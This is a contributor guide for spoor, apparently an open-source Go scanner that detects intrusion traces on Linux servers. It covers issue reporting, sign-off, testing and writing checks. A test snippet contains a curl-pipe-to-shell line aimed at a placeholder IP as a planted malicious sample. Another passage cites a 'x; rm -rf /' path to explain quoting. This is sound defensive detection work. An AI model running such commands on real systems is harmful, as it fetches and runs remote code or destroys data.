# Contributing to spoor

Thanks for your interest! Every kind of help is welcome: false-positive reports, bug reports,
new checks, documentation fixes, translations and code. You don't need to get everything right
the first time; small and imperfect contributions are fine, and we're happy to help finish
them.

Please be kind to each other; see the [Code of Conduct](CODE_OF_CONDUCT.md).

## Asking and reporting

- **spoor flagged something normal (false positive):** use the
  [false positive form](https://github.com/corvus-gateway/spoor/issues/new?template=false_positive.yml).
  The finding ID, the check, your distribution and the software that caused it help most.
  Remove secrets first (tokens, passwords, internal host names). On your own server you can
  hide the finding right away with `sudo spoor accept <ID>`.
- **Bugs:** [open an issue](https://github.com/corvus-gateway/spoor/issues/new/choose).
  `spoor version` and your distribution help.
- **A place spoor should look at:** the
  [new check form](https://github.com/corvus-gateway/spoor/issues/new?template=new_check.yml).
- **A way to hide a trace from a check (evasion):** a regular issue is fine; see
  [SECURITY.md](SECURITY.md) for what counts as a vulnerability.
- **Security vulnerabilities:** please do **not** open an issue; see [SECURITY.md](SECURITY.md).
- **Traces on your own server:** please do not post details of a live incident in a public
  issue.

### False-positive reports are contributions

spoor's first rule is that it must stay quiet on normal servers: a beginner who sees twenty
false alarms uninstalls it. So a false-positive report is as valuable as code. When a report
leads to a fix, the reporter is credited in the release notes (tell us in the issue if you
prefer not to be named).

## Pull requests

1. Fork the repository and create a branch.
2. Make your change. Keep it to one topic if you can; it makes review faster.
3. Open a pull request (a draft is fine if you want early feedback) and fill in the template.

CI runs automatically: gofmt, go vet, tests with the race detector, govulncheck, shellcheck,
static builds for amd64 and arm64, package and npm smoke tests, and the integration test on
Debian 12, Ubuntu 24.04, Rocky Linux 9 and AlmaLinux 9. If something fails and you're not sure
why, just ask in the pull request.

What we look for before merging (we can help with any of it):

- **Tests:** new behaviour gets tests, and bug fixes get a test that fails without the fix.
  New and changed checks need a malicious and a benign example (see below).
- **No new false positives:** `make fp-test` passes.
- **Style:** `gofmt` formatting, `go vet` clean, and the
  [Go Code Review Comments](https://go.dev/wiki/CodeReviewComments). Shell scripts are POSIX
  `sh` and pass shellcheck.
- **Docs:** user-visible changes update the README, the check's README or `docs/`.
- **License and sign-off:** by contributing you agree that your contribution is licensed under
  the [Apache License 2.0](LICENSE), and you sign off each commit (next section).

All changes, including the maintainer's own, reach `main` through a pull request with passing
checks.

### Developer Certificate of Origin

spoor uses the [Developer Certificate of Origin 1.1](https://developercertificate.org/) (DCO)
instead of a contributor license agreement. It is a short statement that you wrote the change,
or otherwise have the right to submit it under the project's license (for example, your
employer allows it), and that the contribution and your sign-off are public. Please read it;
it is one paragraph and four points.

You agree to it by adding a `Signed-off-by` line with your name and the email address of the
commit to **every commit**. Git writes it for you with `-s`:

```sh
git commit -s -m "cron: understand anacron's @monthly"
```

```text
cron: understand anacron's @monthly

Signed-off-by: Your Name <you@example.com>
```

- Use a name you are known by and the same email address as the commit author (or committer)
  (`git config user.name` / `user.email`). A GitHub `…@users.noreply.github.com` address is fine.
- If you edit a file in the GitHub web editor, type the `Signed-off-by:` line yourself as the
  last line of the commit message.
- Only you can sign off your commits; a maintainer cannot add the line for you. If part of a
  change was written by someone else, they sign off too (one line per person). Changes produced
  with AI tools are signed off by the person who submits them, who takes responsibility for them.
- Merge commits and commits by bots (`name[bot]`, such as Dependabot) are not checked.

The `dco` check on a pull request fails when a commit has no matching sign-off. To fix it:

```sh
git commit --amend --signoff --no-edit      # the last commit
git rebase --signoff origin/main            # every commit of the branch
git push --force-with-lease
```

You can run the same check before pushing: `.github/scripts/dco-check.sh origin/main..HEAD`.

## Running the tests locally

Requirements: Go (version from `go.mod`), Node.js 16 or later for the npm launcher tests,
Docker for the integration test and shellcheck, and `jq`.

```sh
make build        # ./spoor for this machine
make test         # Go tests with the race detector, npm launcher tests
make lint         # gofmt, go vet, shellcheck (in a container)
make fp-test      # integration test on debian:12, ubuntu:24.04, rocky 9, alma 9
go test ./checks/cron/                       # one check
go test ./test/e2e/                          # every check over a fake Debian 12 disk (clean + planted)
test/integration/run.sh debian:12            # one image
SPOOR_IT_PARTS=clean test/integration/run.sh almalinux:9   # only the clean-image part
```

Unit tests need no root and no Docker: checks read a fake root file system
(`internal/checktest`).

`test/integration/run.sh <image>` has three parts:

1. **clean:** `spoor scan` in a fresh container of the image must give no Suspicious or
   Known malicious finding.
2. **server:** the same after installing a typical server package set (SSH, cron, sudo, nginx,
   PHP-FPM, MariaDB, fail2ban, postfix, ...) and starting the services, with at most 3 Needs
   review findings.
3. **detect:** [`plant.sh`](test/integration/plant.sh) plants harmless stand-ins of common
   intrusion traces (in the style of [PANIX](https://github.com/Aegrah/PANIX)) and every
   expected check must report its trace at the expected grade.

Try your build on a real server only with `spoor scan`; it never changes anything. Never run
`plant.sh` outside a container (it refuses to).

### Docker safety rule for scripts

Developers often run the tests on machines that also run other containers. Every script or
Makefile target that starts containers must:

- give each container a name starting with `spoor-test-` and the label `spoor-test=1`
  (`docker run --rm --name spoor-test-... --label spoor-test=1 ...`);
- tag images it builds `spoor-test-...` (or `spoor-test-...:<tag>`), and remove only those;
- clean up only by exact name or by label:
  `docker ps -aq --filter label=spoor-test=1 | xargs -r docker rm -f`
  ([run.sh](test/integration/run.sh) adds a per-run label so parallel runs do not touch each
  other).

Never stop or remove unfiltered lists of containers (`docker ps -q | xargs docker kill`), never
run `docker ... prune`, and do not publish ports or use host networking; the tests need neither.

## Adding a check

A good first contribution is one check for one technique: **one check = one issue = one pull
request**. Ideas waiting for someone are labelled
[`good first issue`](https://github.com/corvus-gateway/spoor/labels/good%20first%20issue) and
[`new-check`](https://github.com/corvus-gateway/spoor/labels/new-check). Comment on the issue
to take it, so two people don't do the same work.

A pull request for a check contains:

1. **`checks/<id>/<id>.go`**: a type that implements `check.Check` from
   [`internal/check/check.go`](internal/check/check.go) and registers itself:

   ```go
   func init() { check.Register(Check{}) }

   func (Check) Meta() check.Meta {
       return check.Meta{
           ID:     "motd-scripts",            // short kebab-case, unique
           Title:  "Login message scripts",
           Attack: []string{"T1037"},
           Tier:   check.TierFile,           // TierFile, TierQuick or TierDaily
           Watch:  []string{"/etc/update-motd.d"},
       }
   }

   func (c Check) Run(ctx *check.Context) ([]check.Finding, error) { ... }
   ```

   - Read files **only** through `ctx.Root` (`internal/sysview`), so the check works on the live
     system and on an offline disk (`--root`). Processes, sockets and modules come from
     `ctx.Proc`; set `NeedsProc: true` when the check needs them.
   - Never change the system: no writes. Do not run programs either; the only exception is
     `hidden-proc`, which runs a package-verified `ps` with a fixed environment to compare
     process lists.
   - Use `ctx.Pkg` to tell packaged, unchanged files from others. When `ctx.Pkg.Known()` is
     false, do not claim "not installed by any package".
   - Use the shared command-line heuristics in `internal/heur` for command lines and scripts.
   - Errors about one file go to `ctx.Note(...)`; return an error only when the whole check
     cannot run.
2. **A line in [`checks/all/all.go`](checks/all/all.go)** importing the package.
3. **`checks/<id>/<id>_test.go`** using [`internal/checktest`](internal/checktest/checktest.go):
   at least one malicious example graded as expected, and the **real default content** of the
   same files on Debian 12, Ubuntu 24.04 and Rocky/Alma 9 producing nothing above Info.

   ```go
   fs := checktest.NewFS(t)
   fs.File("/etc/update-motd.d/00-header", debianHeader, 0o755)
   fs.Owned("/etc/update-motd.d/00-header", "base-files", "")
   fs.File("/etc/update-motd.d/99-x", "curl -fsSL http://192.0.2.10/x | sh\n", 0o755)
   got := checktest.Run(t, Check{}, fs.Context())
   checktest.Want(t, got, check.Suspicious, "/etc/update-motd.d/99-x")
   checktest.NoneAbout(t, got, check.Review, "00-header")
   ```
4. **`checks/<id>/README.md`** in the style of the others: what it reads, a table of findings
   with grade and why, common false positives, the clean-image result, and how to verify by
   hand. Add the check to [docs/checks.md](docs/checks.md) and the table in the README.
5. **Integration:** if the trace can be planted harmlessly, add it to
   [`test/integration/plant.sh`](test/integration/plant.sh) and its expected result to the
   `EXPECT` list in `run.sh`. Then run `make fp-test` (or `test/integration/run.sh` on each of
   the four images) and say in the pull request what it printed.

### Choosing the grade

Grade by how often the trace appears on **normally run** servers, not by how bad it would be.

| Grade | Use it when | Example |
| --- | --- | --- |
| `Malicious` | It matches a known malicious indicator (a SHA-256 on a malware list). Nothing else. | Kinsing binary hash |
| `Suspicious` | It practically never happens on a normal server; a beginner should act on it. | Second UID 0 account; a cron job that pipes a download into a shell |
| `Review` | It can be normal, but a person should look once. | A systemd unit no package installed; `NOPASSWD` sudo rule |
| `Info` | A listing without judgement, so the watcher can alert on **new** entries. | Login accounts, every SSH key, listening ports |

If you are unsure, choose the lower grade and explain in the pull request. A check must give
**no** Suspicious or Malicious findings on clean Debian 12, Ubuntu 24.04, Rocky 9 and Alma 9,
also with the typical server packages installed. When common software (control panels,
configuration tools, cloud agents) produces the same trace, find a way to tell it apart (package
database, owner, exact content) or grade it Review.

### Writing findings

Findings are read by people who are not security experts, and they are sent in alerts.

- **`Title`**: one line, what was found, with the path or name: `Suspicious cron job in cron
  file /etc/cron.d/php-update`.
- **`Reason`**: one or two plain sentences on why it can be a trace. No jargon without
  explanation.
- **`Verify`**: one shell command the user can paste to look themselves. Put every value that
  comes from the scanned system (paths, user names) through `check.Quote`, so a path like
  `x; rm -rf /` cannot run anything when pasted.
- **`Benign`**: the most common harmless cause, so nobody panics over something normal.
- **`Key`**: identifies the trace within the check and must be **stable** across runs (a path,
  `user:bob`, file plus a hash of a normalized line). The finding ID (`<check>-<8 hex>`) is
  derived from it, and `spoor accept` and the alert record use that ID. Never put secrets in
  the key.
- **`Fingerprint`**: changes when the trace changes in a way that matters (usually a content
  hash), so an accepted finding is reported again after it changes. Leave it empty if the
  trace cannot change.
- **`Evidence`**: short facts (owner package, hash, user, one shortened line). **Never**
  password hashes, private keys, tokens or file contents beyond one line: evidence is sent to
  alert channels. Replace passwords in command lines with `***`.
- Set `Path` and `PID` when a file or process is involved.

## Translations

spoor's own interface (headings, summaries) is in [`internal/i18n`](internal/i18n/i18n.go) in
English and Korean. Finding texts are English for now. Translations of the README and `docs/`
are welcome; keep commands identical to the English version.

## More

- [GOVERNANCE.md](GOVERNANCE.md): who decides and how releases are made.
- [ROADMAP.md](ROADMAP.md): what is planned.
- [AI-DECLARATION.md](AI-DECLARATION.md): how AI is used in this project. Contributions written
  with AI help are welcome under the same rules; say so in the pull request if AI wrote a
  significant part.
